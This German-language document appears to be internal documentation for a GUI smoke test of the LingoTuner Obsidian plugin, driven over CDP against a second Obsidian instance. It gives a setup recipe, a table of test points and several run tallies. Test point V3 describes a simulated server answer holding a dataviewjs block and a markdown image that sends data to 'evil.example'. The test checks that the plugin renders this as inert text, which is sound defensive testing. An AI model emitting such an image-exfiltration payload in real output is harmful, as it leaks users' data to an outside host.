---
plugin: lingotuner
bereich: internal
summary: "Erfüllt CORE-TEST-02 (b): die Prüfpunkte laufen gegen ein laufendes Obsidian über CDP, nicht von Hand."
---

# GUI-Smoke — LingoTuner gegen ein laufendes Obsidian

Erfüllt CORE-TEST-02 (b): die Prüfpunkte laufen gegen ein **laufendes** Obsidian über CDP,
nicht von Hand. Treiber: `scripts/gui-smoke.ts`, Fixture: `fixtures/vault/`, CDP-Brücke:
`../tools/obsidian-cdp/` (zentral im Dach — wird importiert, nie kopiert).

Der Lauf misst zwei Hälften: **A/B ohne Modell** (Panel, Quellen, Guards) und **C mit
Modell** (Stream, Statusanzeige, Ausgänge, Logbuch). **Seit Welle 20 läuft C ohne `--model` gegen den zentralen LLM-Stub** (`tools/obsidian-cdp/llm-stub.ts`, Modell `stub-modell`): kein LM Studio, keine Last, ein Lauf ist wiederholbar. `--model <id>` fährt C weiter gegen den echten Server auf `http://127.0.0.1:1234`; antwortet dort kein Endpunkt, steht C als **nichts gemessen** da (Exit 1) — nie still grün (CORE-TEST-19). Der Stub antwortet je Lauf mit einer langen (tokengroße Stücke, für C11/C11b), einer kurzen oder einer denkenden Antwort (C8, C8b); `--stub-laenge kurz` macht die Antwort kurz (Gegenprobe der Gültigkeitsbedingung von C11b), `--stub-stuecke absatz` liefert die lange Antwort in absatzgroßen Stücken (Kontrolle C11 gegen den Kit-Fehler vor 0.59.0). Die Bilanz hat vier Zustände (grün · rot · übersprungen · nichts gemessen), die Soll-Liste (84 Punkte, Stand Welle 38) ist der Nenner; „übersprungen“ ist nur, was in dieser Lage nicht anwendbar ist (`prefers-reduced-motion`, die per Hand abgedeckte Markierung). `--port` ist Pflicht.

> **Pfade seit Welle 41:** Der Fachcode liegt im obsidian-kit (`src/apps/lingotuner/`, Tests `tests/apps/lingotuner/`), hier vendort nach `src/vendor/kit-app/lingotuner/`. Ältere Einträge unten nennen die damaligen Pfade (`src/…`, `main.ts`, `tests/…`).

## Rezept: Zweitinstanz, eigenes Profil, eigener Port

Die reguläre Instanz auf `9222` gehört möglicherweise einer anderen Session. Sie wird
nicht angefasst — kein Attach, kein Quit, kein Fenster nach vorn. Der richtige Ort für
diesen Lauf ist eine Zweitinstanz: die Sperre hängt am **Profil**, nicht am Rechner.

Der Treiber misst im **eigenen Staging-Vault** (`$STAGING_VAULTS_DIR/lingotuner`), nie im
Arbeits-Vault. Wo dieses Verzeichnis liegt, sagt die Umgebung (`~/.zshenv`) und
`obsidian-plugins/AGENTS.md` § Staging-Vaults — **hier steht nur die Variable, nie ihr Wert**
(CORE-META-14; ein Beispielwert in der Doku ist ein zweiter Ort und gabelt die Konvention).

```bash
echo "$STAGING_VAULTS_DIR"                                   # muss gesetzt sein (~/.zshenv)
npm run build && npm run smoke:gui -- --setup                # Vault aus fixtures/vault/

UD=/tmp/obs-test-lingotuner; mkdir -p "$UD"
lsof -nP -iTCP:9341 -sTCP:LISTEN && echo "Port belegt — anderen nehmen"
node -e 'const p=process.env.STAGING_VAULTS_DIR+"/lingotuner";require("fs").writeFileSync(process.argv[1]+"/obsidian.json",JSON.stringify({vaults:{lingotuner:{path:p,ts:Date.now(),open:true}}}))' "$UD"

# Die Versionsnummer VOR dem Kopieren nachsehen — ein frisches Profil startet sonst mit der
# GEBUENDELTEN Obsidian-Version, und ein `|| true` liefe still ins Leere:
ls ~/Library/Application\ Support/obsidian/*.asar
cp ~/Library/Application\ Support/obsidian/obsidian-1.14.0.asar "$UD"/

/Applications/Obsidian.app/Contents/MacOS/Obsidian --user-data-dir="$UD" --remote-debugging-port=9341 &
PID=$!                       # merken — SO wird sie beendet, nie mit pkill/killall/quit app

python3 ~/.claude/hooks/obsidian-cdp-lock.py acquire --label lingotuner \
  --intent "GUI-Smoke Zweitinstanz :9341" --exclusive focus --ttl 1800
# Gegen den Stub (Default) reichen 600 s; mit `--model` fährt Teil C echte LLM-Läufe (C8 mit Denken) und braucht 1800:
# mit 900 lief der Lock am 2026-09-08 mitten im Lauf ab.
npm run smoke:gui -- --port 9341
python3 ~/.claude/hooks/obsidian-cdp-lock.py release

kill "$PID"
```

Der Lock ist die **Eintrittskarte** des CDP-Guards, auch für die Zweitinstanz — ohne ihn
kommt niemand durch. `release` gehört unmittelbar hinter den Lauf; Committen und Doku
brauchen den Port nicht. Ist der Lock belegt: `acquire` im 5-Sekunden-Takt pollen, nicht
`status` beobachten.

**Beenden nur über die gemerkte PID.** `pkill -f Obsidian`, `killall Obsidian` und
`osascript … quit app "Obsidian"` träfen die reguläre Instanz auf 9222 und töteten die
Messreihe einer fremden Session; der CDP-Guard blockt sie ohnehin.

**Teil C braucht CORS — und der Endpunkt gehört dir nicht.** Ein lokaler Endpunkt ohne
`Access-Control-Allow-Origin` lässt den Preflight scheitern; das Plugin meldet das korrekt
(„Der Server ist erreichbar, aber der Browser hat den Stream blockiert (CORS)"), aber C ist
dann nicht messbar. Geprüft wird das **lesend**:

```bash
curl -s -o /dev/null -w '%{http_code}\n' http://127.0.0.1:1234/v1/models          # laeuft er?
curl -s -i -X OPTIONS http://127.0.0.1:1234/v1/chat/completions \
  -H 'Origin: app://obsidian.md' -H 'Access-Control-Request-Method: POST' | head -5   # CORS?
```

⚠️ **Fehlt CORS, wird der Server NICHT selbst neu gestartet.** `lms server start` (auch
ohne Flags) schreibt die Server-Konfiguration dauerhaft nach
`~/.lmstudio/.internal/http-server-config.json` — samt `networkInterface`. Ein Neustart mit
dem CLI-Default bindet den Server auf `127.0.0.1` und sperrt damit **andere Rechner im Netz**
vom Inferenz-Server aus; lokal sieht danach alles grün aus, der Schaden entsteht woanders und
fällt hier nicht auf. Dieselbe Gattung wie ein Obsidian-Quit auf eine fremde Messreihe, nur
ohne Lock, der davor schützt. Wer CORS braucht, stimmt sich ab, statt zu starten — und wenn
C deshalb rot bleibt, ist das ein protokollierter roter Punkt mit Grund, keine Reparatur.

## Prüfpunkte

Vor Abschnitt A prüft der Treiber, ob die Plugin-Stile geladen sind, und bricht sonst ab.

Stand des letzten Laufs: **2026-09-11, 10:1x CEST** (Fix-Runde 1 nach der Review), Obsidian **1.14.0**, Zweitinstanz auf
`:9341`, Vault `$STAGING_VAULTS_DIR/lingotuner`, Endpunkt LM Studio `127.0.0.1:1234`
(`qwen/qwen3.6-27b`, vom Treiber aus der Modellliste des Servers gewählt — siehe
„Modellwahl" unten). An dem Tag ist der Antwortbereich auf `obsidian-kit` 0.34.0
(`buildStreamArea`/`createStableWriter`) umgestellt worden und das Panel zu **einem**
Rollbereich geworden; C9/C9b tragen seitdem eine andere Frage, C11/C11b/C9c sind neu.

| Id | Name | misst | Zustand | Datum |
|---|---|---|---|---|
| A1 | Plugin geladen | `app.plugins.plugins.lingotuner` — mit Restricted-Mode-Freischaltung, aber **nur** im eigenen Staging-Vault | grün | 2026-09-07 |
| A2 | Befehle registriert | `open-panel` und `tune-selection` in `app.commands.commands` | grün | 2026-09-07 |
| A3 | Panel öffnet | `open-panel` erzeugt ein Leaf mit `.lt-panel` | grün | 2026-09-07 |
| A4 | Ribbon-Knopf und Tab tragen dasselbe eigene Icon | die Ansicht nennt ihr Icon (`getIcon()`), Ribbon-Knopf `LingoTuner` und Tab-Kopf tragen je ein SVG mit der Klasse `lucide-<Name>`; der Name ist nicht `sliders-horizontal` (Icon von settings-assistant und koda-agent) | grün | 2026-10-25 |
| B1 | drei Quellen-Chips | `.lt-source-chip` × 3 (Markierung · Aktive Notiz · Textfeld) | grün | 2026-09-07 |
| B2 | vier Regler | `.lt-dial-input` × 4 (directness, context, social, semantics) | grün | 2026-09-07 |
| B3 | vier Preset-Chips | `.lt-preset-chip` × 4 (`BUILTIN_PRESETS`) | grün | 2026-09-07 |
| B4 | Notiz als Quelle erkannt | `.lt-source-line` ohne `is-blocked`, mit Zeichenzahl — die Naht Tracker→Panel | grün | 2026-09-07 |
| B5 | Noop sperrt Tunen | alle Regler 0 + keine Anmerkung → `.lt-run` disabled | grün | 2026-09-07 |
| B6 | Regler gibt Tunen frei | social auf +2 → `.lt-run` aktiv | grün | 2026-09-07 |
| B7 | Preset zeigt (angepasst) | `.lt-preset-custom` trägt **Text**, sobald die Regler kein Preset mehr treffen (der Span selbst steht immer da — siehe unten) | grün | 2026-09-07 |
| B8 | Textfeld-Quelle zeigt Textarea | Quelle „Textfeld" rendert `.lt-freetext` | grün | 2026-09-07 |
| B9 | Lesemodus blockiert die Quelle | Notiz auf `mode: preview` → `.lt-source-line.is-blocked` | grün | 2026-09-07 |
| B10 | Tippen ins Textfeld behält den Fokus | `execCommand("insertText")` in `.lt-freetext`, dann `selectionchange` gefeuert; der Fokus darf **1200 ms lang nicht wegfallen** (Poll auf den negativen Zustand), danach trägt die Textarea `abc` | grün | 2026-09-08 |
| B11 | Tippen überlebt das Ende eines Laufs | **während** des Streams in `.lt-note` tippen; nach dem Schluss-`draw()` liegt der Fokus noch dort und der Text steht | grün | 2026-09-08 |
| C1 | Stream liefert Ergebnis | `.lt-status.is-ok` und nichtleere `.lt-preview` nach einem echten Lauf | grün (49 Zeichen) | 2026-09-11 |
| C2 | Kopieren freigegeben | `.lt-out-copy` nicht mehr disabled, sobald ein Ergebnis steht | grün | 2026-09-07 |
| C3 | Notiz ersetzen schreibt Body | Datei ändert sich, `---\ntype: draft\n---` steht weiter oben — Frontmatter überlebt | grün | 2026-09-07 |
| C4 | Neue Notiz entsteht | eine Datei mit `(tuned)`/`(getunt)` im Namen taucht auf | grün (`Mail-Entwurf (getunt).md`) | 2026-09-07 |
| C5 | `is-checking` animiert | `getComputedStyle(".lt-status .okit-status-icon svg").animationName === "okit-status-spin"` **während** des Streams | grün | 2026-09-07 |
| C6 | Logbuch anlegen und anhängen | nach zwei Läufen: `LingoTuner/LingoTuner YYYY-MM.md` mit `type: lingotuner-log` und zwei `## `-Einträgen | grün (2 Einträge) | 2026-09-07 |
| C7 | Ersetzen-Ziel sperrt bei geänderter Quelle | Editor-Inhalt ändern → `.lt-out-replace-note` disabled (Guard „Quelle geändert") | grün | 2026-09-07 |
| C8 | Gedanken-Block während des Streams | eigener, absichtlich abgebrochener Lauf mit eingeschaltetem Denken: `.okit-stream-reasoning` steht im DOM, **während** `.lt-status` auf `is-checking` steht | grün (48 Zeichen, Stub) | 2026-10-12 |
| C8b | Gedanken-Text wächst während des Streams | im selben Lauf: erst die Länge von `.okit-stream-reasoning pre`, dann eine größere, solange `.lt-status` auf `is-checking` steht (der Block steht nicht nur da, er wächst) | grün (48 → 72 Zeichen, Stub) | 2026-10-12 |
| C8c | Denkblock kopierbar | im selben Lauf: `navigator.clipboard.writeText` wird im Renderer aufgezeichnet, ein Klick auf `.okit-stream-reasoning-copy` ruft es genau einmal mit dem Anfang des Denktexts auf, der Block (`details.open`) bleibt, die Quittung `is-copied` steht | grün | 2026-10-18 |
| C8d | Gegenprobe zu C8c | `writeText` lehnt ab — dann darf der Knopf **nicht** quittieren, sonst wäre die Quittung von C8c kein Beleg fürs Kopieren | grün | 2026-10-18 |
| C9 | jedes Bedienelement ist erreichbar (natürliche Höhe) | Panel künstlich gefüllt, dann je `.lt-run`/`.lt-refine`/`.lt-reset`/`.lt-out`/`.lt-freetext`/erster `.lt-dial-input`: `scrollIntoView`, danach trifft `elementFromPoint` auf die Mitte noch das Element? Ohne Fläche = unerreichbar | grün (8 von 8, Panel 6629 px in 760 px) | 2026-09-11 |
| C9b | dasselbe auf einem **kurzen Panel** | Leaf-Höhe auf 420 px gedrückt, danach zurückgesetzt — deckt den geteilten rechten Seitenbereich ab | grün (8 von 8, Panel 6629 px in 420 px) | 2026-09-11 |
| C9c | Gegenprobe zu C9/C9b | `.lt-panel` bekommt `overflow: hidden` — dann **muss** mindestens ein Element unerreichbar werden, sonst misst die Probe nichts; **dieselbe Menge** wie C9, nur ohne Scrollen | grün (6 von 8 unerreichbar) | 2026-09-11 |
| C9d | Quell-Textfeld und Regler erreichbar | eigener Punkt am Ende von Teil C: Quelle auf „Textfeld", füllen, `.lt-freetext` + erster `.lt-dial-input` messen, Quelle im `finally` zurück — C9/C9b laufen bei Quelle „Notiz" und berühren das Feld nie | grün (2 von 2, Panel 6803 px in 760 px) | 2026-09-11 |
| C10 | Zurücksetzen fragt nach und räumt | mit Runden: Klick auf `.lt-reset` öffnet den Bestätigungsdialog; nach dem Bestätigen 0 Runden, kein `.lt-reset`, Leerzustand da | grün (vorher 2 Runden) | 2026-09-11 |
| C11 | Panel folgt dem Strom | `messeFolge` der Brücke (Selektor `.lt-panel`, MutationObserver im Renderer): nach jedem Stand ist der Abstand zum Ende ≤ 24 px, mindestens 3 Stände und 48 px Zuwachs; der Bereich muss vor der Störung gefolgt sein | grün (Abstand 0/1/1/0/0/1 px nach 6 Ständen, Überlauf bei Beginn 94 px; Stub, tokengroße Stücke) | 2026-10-14 |
| C11b | Hochscrollen im Strom wird respektiert | die Störung (`scrollTop = 0`) löst bei Überlauf ≥ 80 px aus (sonst **nichts gemessen**); bewertet wird die größte Abweichung des `scrollTop` nach der Störung gegen den Stand zur Störungszeit (Toleranz 4 px, mindestens 3 Stände) | grün (Störung bei Überlauf 153 px, Abweichung 0 px); **Gegenprobe:** ein Beobachter, der nach jeder Änderung `scrollTop = scrollHeight` setzt, macht genau diesen Punkt rot (Abweichung 192 px) | 2026-10-14 |
| C11c | Zurück am Ende folgt das Panel wieder | nach der Störung scrollt die Messung ans Ende (`scrollTop = scrollHeight`); danach ist der Abstand zum Ende wieder ≤ 24 px (Wiederaufnahme, zweite Hälfte der Regel e) | grün (Abstand 0/1/1/0/0/1 px nach 6 Ständen; Stub mit 60 Absätzen) | 2026-10-14 |
| S1 | Fake-Manager liefert den Apple-Endpunkt nur bei Opt-in | `list({capability})` ohne, `list({…, transports:["http","shortcuts"]})` mit Apple — misst den Fake selbst, damit S2 nicht grün wird, ohne dass das Opt-in je gebraucht wurde | grün | 2026-10-01 |
| S2 | Dropdown zeigt „Apple Intelligence (on-device)“ | Optionen der Endpunkt-Auswahl im Settings-Tab (`transports`-Option des Kit-Bausteins) | grün | 2026-10-01 |
| S3 | Wahl → Quelle traegt `transport: "shortcuts"` | Dropdown wie ein Nutzer setzen (`change`), dann `llm.resolve()` (`transport === "shortcuts"`); der Hinweis zu den Grenzen („4096“) steht im Tab | grün | 2026-10-01 |
| S4 | Lauf öffnet die `shortcuts://`-URL mit dem gefalteten Prompt | `window.open` **vor** dem Klick gestubbt (sonst öffnet die Zweitinstanz die Kurzbefehle-App), im `finally` zurückgebaut; URL beginnt mit `shortcuts://`, trägt den Namen und den Prompt | grün | 2026-10-01 |
| S5 | Zeitüberschreitung zeigt die Kurzbefehl-Meldung | Kurzbefehl-Frist 3 s, kein Callback: Status `is-error`, Text nennt „Apple Intelligence“, kein „(408)“ | grün | 2026-10-01 |
| V1 | Token geht als Platzhalter an den Server, im Ergebnis steht das Original | Fake-Server zeichnet den Body auf und spiegelt den Platzhalter, den er sah; Eingabe über `api.tune` mit `Bearer <≥16 Zeichen>`: im Body kein Original, ein `[redacted-…]`, im Ergebnis das Original zurück | grün | 2026-10-09 |
| V2 | Schlüssel steht nicht mehr in `data.json`, der Server bekommt ihn trotzdem | Endpunkt **mit** Klartext-Schlüssel setzen, `llm.resolve({ force: true })`, dann `data.json` lesen: kein Schlüssel, `secretId` da; am Server `Authorization: Bearer <Schlüssel>` | grün | 2026-10-09 |
| V3 | Antwort mit Code-Block-Prozessor und Bild rendert als Text | Panel-Lauf, der Server antwortet mit einem ```` ```dataviewjs ````-Block und `![x](https://evil.example/?d=…)`: im `.okit-stream-body` kein `img`, kein `pre`, der Text zeigt „dataviewjs“ | grün | 2026-10-09 |
| H2 | Einstellungen: jedes Öffnen zeigt den aktuellen Stand | ein Preset bei geschlossenem Tab anlegen, Einstellungen öffnen: die Zeile steht unter „Saved presets“; Preset entfernen, neu öffnen: die Zeile ist weg. Gelesen mit dem Dach-Baustein `oeffnePluginEinstellungen`/`oeffneBereich`. Gegenprobe: ohne `installUpdateOnShow` im Tab rot (0/0/0, gemessen am Stand 93da9ac) | grün | 2026-12-11 |
| H3 | Einstellungen: Warnzeichen nur, wo etwas fehlt | ohne Endpunkt-Zeile steht an „Connection“ die Warnung „No endpoint set up“; kommt die Zeile zurück, verschwindet sie auf der offenen Seite. Bild mit `--bilder` (`settings-warnung.png`) | grün | 2026-12-11 |
| ML1 | Modellzeile: eine Zeile, zwei Modelle, Name, Ansage | gegen einen Stub mit **zwei** Modellen: genau eine `.okit-model-bar` in `.lt-model-row`, das Dropdown trägt „Automatisch“ und beide Modelle, hat einen `aria-label`, „Neu laden“ (echter Klick) sagt „2 Modelle geladen“ an (`aria-live`) | grün | 2026-10-25 |
| ML2 | Modellzeile: der Wechsel wirkt | Wahl B im Dropdown: `llm.modelInUse()` meldet B, ein Lauf schickt B (der Stub schneidet den Body mit); das Zeilen-Modell war vorher A (Gegenprobe) | grün | 2026-10-25 |
| ML3 | Modellzeile: Denk-Steuerung in der Zeile | `.okit-model-bar .okit-thinking-control` genau einmal, im Panel insgesamt einmal, in `.lt-run-row` keiner (Gegenprobe); seit Kit 0.73.0 ist die Steuerung ein Dropdown, kein Knopf | grün | 2026-11-01 |
| ML4 | Modellzeile: Sperre im Lauf | während eines (verlangsamten) Laufs sind Dropdown und „Neu laden“ gesperrt, davor und danach frei (Gegenprobe) | grün | 2026-10-25 |
| ML5 | Modellzeile: kein Voll-Draw beim Modellwechsel | eine Marke am Lauf-Knopf überlebt einen Modellwechsel (dasselbe Element, kein Neuaufbau), ein Quellenwechsel (Voll-Draw) löscht sie (Gegenprobe im selben Punkt) | grün | 2026-10-25 |
| ML6 | Endpunktwechsel in den Einstellungen: die Stufenwahl der Modellzeile erscheint im offenen Panel ohne `refresh()` | Stub A ohne LM-Studio-Pfad (Backend unbekannt, Modell ohne erkannte Familie: keine Stufenwahl), dann das Adressfeld der ersten Zeile in den Einstellungen auf Stub B (mit `/api/v0/models`, Backend `lmstudio`) setzen (Commit bei blur wie für einen Nutzer), Einstellungen schließen; ohne `refresh()` muss die Stufenwahl in der Modellzeile stehen. Gegenprobe im selben Punkt: nach einem `refresh()` steht sie (die Zeile kann sie zeigen), sonst „nichts gemessen“. **Mutationsprobe (2026-11-03):** ohne `onResolved` in `main.ts` rot (Stufenwahl 0, nach `refresh()` da), mit grün | grün | 2026-11-03 |
| ML7 | Modellzeile im Seitenleisten-Panel: die Denkstufe ist unter 340 px Zeilenbreite auf ihr Zeichen gefaltet, der Modellname bleibt lesbar (Kit 0.77.1) | die rechte Seitenleiste auf 300 px (Zeile 276 px), Endpunkt auf einen eigenen Stub mit LM-Studio-Pfad und dem Modell `qwen3-8b` (sonst steht keine Stufenwahl da); gemessen: Breite der Stufenwahl (verlangt bis 80 px) und wie viele Zeichen des gewählten Namens (`qwen3-8b (saved)`) in den Text-Platz des Dropdowns passen (Canvas-Breite gegen Innenbreite, verlangt alle). Die Seitenleistenbreite geht danach zurück. Ist die Zeile ≥ 340 px breit, bleibt der Punkt „nichts gemessen“. **Mutationsprobe (2026-11-03):** mit der alten Schwelle (`width < 260px` in `MODEL_BAR_CSS`) rot (Stufenwahl 107 px, Dropdown 119 px, 10 von 16 Zeichen lesbar), mit 340 px grün (46 px, 180 px, 16 von 16) | grün | 2026-11-03 |
| GR1 | Modellzeile mit Gruppen je Endpunkt (obsidian-kit 0.89.0) | Gegenprobe zuerst: ohne Manager keine `optgroup`. Dann der zentrale Fake-Manager (`installFakeManager`, drei Endpunkte `lm`, `zwei`, `aus` unerreichbar): eine Gruppe je Endpunkt, Standard-Eintrag und Modelle, bei `aus` eine gesperrte Option „not reachable“; die Wahl `z-zwei` unter `zwei` schreibt `choice = { endpointId: "zwei", model: "z-zwei" }` in die data.json. Steht der Fake im Slot, die Zeile aber ohne Gruppen da, ist der Punkt rot, nicht „nichts gemessen“. **Mutation** (`--mutation endpoints`, `llm.endpoints()` leer): rot | grün | 2026-11-14 |
| GR2 | Verwaiste Wahl | der Manager schaltet `zwei` ab (`fakeManagerAendere`), neu aufgelöst: die Zeile zeigt „Automatic (…)“ mit Warnzeichen „zwei is switched off“, die gespeicherte Wahl bleibt in der data.json; wieder an: die Wahl gilt wieder, ohne Warnzeichen. Ausgangslage vorher gemessen (Wahl gezeigt, kein Warnzeichen) | grün | 2026-11-14 |
| GR3 | Selbst-Abo der Zeile | das Plugin hängt selbst am Manager (`main.ts`: `panel().refresh()` + `reloadModels()`, ein Voll-Draw baut die Zeile neu); für die Messung sind beide Aufrufe Zähler ohne Durchruf. Der Manager entfernt `aus` und meldet „changed“: die Zeile zeichnet sich neu (drei Gruppen → zwei), dasselbe `select`-Element, mindestens ein Hörer hat die Meldung bekommen. **Mutation** (`--mutation abo`, weder `llm.subscribe` noch `api.on` melden etwas): rot | grün | 2026-11-14 |
| N3 | Denk-Dropdown im Panel: eine Wahl wird gespeichert | im Dropdown der Modellzeile eine andere Stufe wählen (`change`): `settings.request.thinking.transform` und das Dropdown tragen sie, danach geht die Ausgangsstufe zurück; vor der Messung `refresh()` (siehe Task „Denk-Steuerung der Modellzeile füllt sich erst nach refresh()“) | grün | 2026-11-01 |
| N4 | Die Einstellung „Stufenwahl im Chat“ entfällt | Abschnitt Anfrage offen (Temperatur-Feld da, Gegenprobe der Suche): keine Zeile „Stufenwahl im Chat“; in der Modellzeile steht das Dropdown, ein Denk-Knopf nie. **Mutationsprobe:** mit `levelPicker: true` an der Verbindung ist N4 rot | grün | 2026-11-01 |

**Bilanz des letzten Laufs (Welle 38, Pin obsidian-kit 0.113.0 / code-kit 0.93.0, 2026-11-25, Zweitinstanz über `messlauf.sh`, fremdes HOME): 84 grün · 0 rot · 0 übersprungen · 0 nichts gemessen — von 84 Prüfpunkten.** Am Pin 0.112.0 war C9 rot: die klebende Fußzeile reichte bis an den unteren Rand, dort lag am Desktop die Statusleiste über „Discard“; 0.113.0 hält die Statusleiste als Innenabstand frei. Neu: B12 (Preset speichern über den Kit-Dialog `promptText`). G1/G2 und N1–N4 laufen seitdem gegen eigene Stubs: vorher hingen G2, N3 und N4 an einem echten Server auf `127.0.0.1:1234` und waren ohne laufendes LM Studio rot (gemessen am Stand 7fb563e, 80 grün · 3 rot), statt gemessen zu werden. R3 (230 px) war nach dem Umstieg der Quelle auf den Segment-Schalter rot (er bricht nicht um) und ist mit der Layoutregel `.lt-sources` grün.

**Bilanz davor (Welle 30, Pin obsidian-kit 0.77.1 / code-kit 0.40.0, 2026-11-03, Zweitinstanz mit echtem HOME, Obsidian 1.15.0): 75 grün · 0 rot · 1 übersprungen · 0 nichts gemessen — von 76 Prüfpunkten** (Baseline am Stand vor dem Pin 0.77.1: 74/0/1/0 von 75; neu ML7; die Mutationsprobe mit der alten Faltschwelle gibt ML7 rot, 74/1/1/0). Der erste Entwurf von ML7 fuhr mit den Modellen der Punkte davor und fand keine Stufenwahl (nichts gemessen), danach mit einem langen Namen und fand ihn nicht lesbar (rot, zu streng für eine Zeile von 276 px): gemessen wird jetzt ein kurzer Name und die Faltung.

**Bilanz davor (Welle 30, Pin obsidian-kit 0.76.1 / code-kit 0.40.0, 2026-11-03, Zweitinstanz mit echtem HOME, Obsidian 1.15.0): 74 grün · 0 rot · 1 übersprungen · 0 nichts gemessen — von 75 Prüfpunkten** (Baseline am Stand vor dem Pin: 73/0/1/0 von 74; neu ML6, der echte Endpunktwechsel; zwischendurch ML6 rot, bis `onResolved` verdrahtet war). Der Status-Indikator ist der Kit-Baustein (`okit-status`, `lt-status` bleibt als Haken an der Wurzel), C5 misst die Animation `okit-status-spin`.

**Bilanz davor (Welle 29, Pin obsidian-kit 0.74.0 / code-kit 0.40.0, 2026-11-01, Zweitinstanz mit echtem HOME, Obsidian 1.15.0): 73 grün · 0 rot · 1 übersprungen · 0 nichts gemessen — von 74 Prüfpunkten** (Baseline am Stand vor dem Pin: 73/0/1/0 von 74; nach dem Pin ohne Anpassung N3 und ML3 rot, weil die Denk-Steuerung der Modellzeile seitdem ein Dropdown ist). N3, N4 und ML3 sind auf das Dropdown umgestellt, N4 prüft die fehlende Einstellungszeile (Mutationsprobe: mit `levelPicker: true` rot).

**Bilanz des letzten Laufs (Welle 27, Modellzeile, 2026-10-25, Zweitinstanz mit echtem HOME, Obsidian 1.14.5): 73 grün · 0 rot · 1 übersprungen · 0 nichts gemessen — von 74 Prüfpunkten** (vorher am Stand mit dem eigenen Icon: 67/0/1/0 von 68; Pin-Stand ohne Umbau wie die Baseline). Neu: ML1–ML5 (die Modellzeile des Kits im Panel) und H2 (der Öffnen-Haken des Einstellungen-Tabs). Gegenproben je Lauf mit einem Wegwerf-Build, jede genau am erwarteten Punkt: Sperre aus (`disabled: () => false`) → **ML4 rot**; `onChange` zeichnet das Panel neu → **ML5 rot** (die Marke am Lauf-Knopf ist weg) und als Folge ML2; die Denk-Steuerung nicht mehr in die Zeile gereicht (Wegwerf-Build zerstört das Panel: 17 rot, darunter ML3 mit 0 Knöpfen in der Zeile); `hide()` baut den Haken ab → **nur H2 rot** (Aufbauten 0 / 0 / 0 statt 0 / 2 / 4). Eine Marke im Tab-Container als erste Fassung von H2 fing die letzte Mutation nicht (auch der native Aufbau leert den Container): H2 zählt jetzt die Aufrufe des vollen Aufbaus. Der Fixture-Vault zeigt die Zeile mit einem Stub mit zwei Modellen; ein Lauf gegen die Claude-API bleibt Handpunkt.

**Bilanz des letzten Laufs (Welle 27, 2026-10-25, Zweitinstanz mit echtem HOME, Obsidian 1.14.5): 67 grün · 0 rot · 1 übersprungen · 0 nichts gemessen — von 68 Prüfpunkten** (Baseline am Stand `1d7055a`: 66/0/1/0 von 67). Neu: A4, Ribbon-Knopf und Tab tragen dasselbe eigene Icon (`speech`). Gegenproben je Lauf mit einem Wegwerf-Build: nur das Ribbon mit dem alten Namen → **genau A4 rot** (Ribbon `lucide-sliders-horizontal`, Tab `lucide-speech`); `PANEL_ICON` auf den alten Namen → genau A4 rot (alle drei gleich, aber das Icon der Schwester-Plugins). Das Icon wurde vorab in beiden Lagen gerendert (Obsidian 1.14.5 mit kopierter `.asar` und gebündeltes 1.12.4 ohne Auto-Update; `speech` hat in beiden Formen) und neben `audio-lines`, `message-square`, `replace`, `sparkles`, `scan-text`, `flask-conical` in 16, 18 und 24 px, hell und dunkel angesehen: bei 16 px nicht mit einem Nachbarn zu verwechseln.

**Bilanz des letzten Laufs (Welle 21, 2026-10-14, Zweitinstanz mit echtem HOME, Obsidian 1.14.4): 54 grün · 0 rot · 1 übersprungen · 0 nichts gemessen — von 55 Prüfpunkten** (Baseline am unveränderten Stand `b144ffd` im Wegwerf-Klon: 53/0/1/0 von 54). Neu: C11c, die Folge-Messung ist die zentrale `messeFolge`, der Apple-Manager (Abschnitt S) läuft über den zentralen Fake-Manager mit `transport`, der Treiber meldet einen Abbruch-Schritt an (Plugin-Einstellungen und Manager-Slot). **`kill -INT` mitten in Abschnitt S:** Exit 130 nach 2 ms Aufräumen, Manager-Slot leer, Endpunkte und Regler wie im Fixture, Bilanz gedruckt (37 grün · 0 rot · 18 nichts gemessen). **Zwei Läufe im selben Prozess flaken nicht mehr:** drei Läufe hintereinander je 54/0/1/0 (Ursache nicht einzeln isoliert; geändert hat sich, dass die Einstellungen am Ende auf den Stand vor dem Lauf zurückgeschrieben werden). ⚠️ Unter fremdem `HOME` (nicht mehr gefahren) lief derselbe Treiber 29/7/1/17: das Plugin erreichte den Stub nicht.

**Bilanz des letzten Laufs (Welle 20, 2026-10-12, Stub-Umstieg und Kit 0.59.0): 53 grün · 0 rot · 1 übersprungen · 0 nichts gemessen — von 54 Prüfpunkten**, ohne `--model` (Kit 0.57.0 nach dem Umstieg und 0.59.0 nach der Hebung gleich). Gegenüber Welle 19 (35/0/1/17 von 53) wechseln die 17 Punkte C1–C11b, B11, B11b (ohne Modell „nichts gemessen“) zu **gemessen gegen den Stub**; neu ist C8b. **C11b ist unter gültigen Bedingungen grün** (Kit 0.57.0 und 0.59.0); mit kurzer Antwort (`--stub-laenge kurz`) steht er als „nichts gemessen“ da, mit absichtlich entfernter `atBottom`-Prüfung in der vendorten `stream-area.ts` ist er rot (Stand wandert 114 → 1947 px). **Die Rotwerte von Welle 19 (54–73 px, mit Modell) sind damit dem alten Treiber zuzurechnen**, nicht dem Kit: er löste die Störung nach festem `gesamt >= 2` ohne Gültigkeitsbedingung aus und zählte den Messpunkt nach dem Schluss-Draw mit. Die Kontrolle C11 mit absatzgroßen Stücken war auf Kit 0.57.0 bei 6/7 (Rest bis 117 px) und ist ab 0.59.0 (`withFollow`) 7/7. Bekannt offen: zwei Läufe im selben Prozess flaken (B11, B11b, C3, C10 im zweiten) — eine Bilanz zählt nur nach frischem Start.

**Bilanz davor (Welle 19, 2026-10-12, Treiber-Umbau auf `bilanz.ts`, Kit 0.57.0): ohne Modell 35 grün · 0 rot · 1 übersprungen · 17 nichts gemessen — von 53 Prüfpunkten** (alter Treiber, gleiche Lage: 35 grün · 0 rot · 18 übersprungen von 53; 17 der 18 waren „kein Modell gewählt“ und sind jetzt „nichts gemessen“). Mit `--model qwen/qwen3.6-27b`: **50 grün · 1 rot · 1 übersprungen · 1 nichts gemessen**. Rot ist C11b (nach künstlichem `scrollTop = 0` steht das Panel bei 54–73 px statt < 40), **vorher schon rot**: gleicher Befund mit dem Build von Tag 0.9.0 und dem alten Treiber, also nicht durch den Umbau entstanden; in Welle 15 (2026-10-09, Kit 0.51.2) war C11b grün, Ursache offen. C8 ist nichts gemessen (das Modell liefert ohne Denken keinen `reasoning_content`).

